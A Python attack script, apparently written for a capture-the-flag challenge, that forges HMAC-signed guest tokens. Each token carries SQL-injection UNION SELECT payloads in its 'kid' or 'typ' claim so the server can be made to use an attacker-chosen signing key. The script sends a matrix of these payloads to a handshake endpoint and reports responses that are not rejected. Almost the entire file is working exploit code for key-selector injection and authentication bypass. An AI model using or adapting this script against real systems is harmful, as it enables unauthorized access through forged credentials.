#!/usr/bin/env python3
"""Broader SQLi-in-claim key-selector matrix (Continuum-style: UNION SELECT chosen key)."""
import sys, json, base64, hmac, hashlib, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
def mkpub():
    priv = ec.generate_private_key(ec.SECP256R1())
    return base64.b64encode(priv.public_key().public_bytes(
        serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint)).decode()
def hs(tok):
    return gw.http_post_json("/api/transport/handshake", {"guest_token": tok, "client_pub": mkpub()})
def tok_of(claims, key):
    p = json.dumps(claims, separators=(",", ":")).encode()
    return b64u(p) + "." + b64u(hmac.new(key, p, hashlib.sha256).digest())

def main():
    now = int(time.time())
    TM = ["' UNION SELECT '{K}' -- ", "' UNION SELECT '{K}' -- -", "' UNION SELECT '{K}' #",
          "x' UNION SELECT '{K}' -- ", "' OR 1=1 UNION SELECT '{K}' -- ", "' UNION ALL SELECT '{K}' -- ",
          "' UNION SELECT '{K}' /*", "\" UNION SELECT '{K}' -- ", "') UNION SELECT '{K}' -- ",
          "' UNION SELECT '{K}' -- ", "' UNION SELECT '{K}' LIMIT 1 -- "]
    n = 0; hit = 0
    for field in ["kid", "typ"]:
        for key in ["mykey42", "test"]:
            for i, tm in enumerate(TM):
                claims = {"typ": "guest", "sub": "guest-x", "iat": now}
                claims[field] = tm.format(K=key)
                t = tok_of(claims, key.encode())
                st, hd, b = hs(t)
                n += 1
                if st != 400:
                    hit += 1
                    print("HIT!!!", field, key, i, "=>", st, b[:200], flush=True)
                time.sleep(0.65)
            print("done", field, key, "n", n, "hits", hit, flush=True)
    print("DONE n", n, "hits", hit, flush=True)

if __name__ == '__main__':
    main()
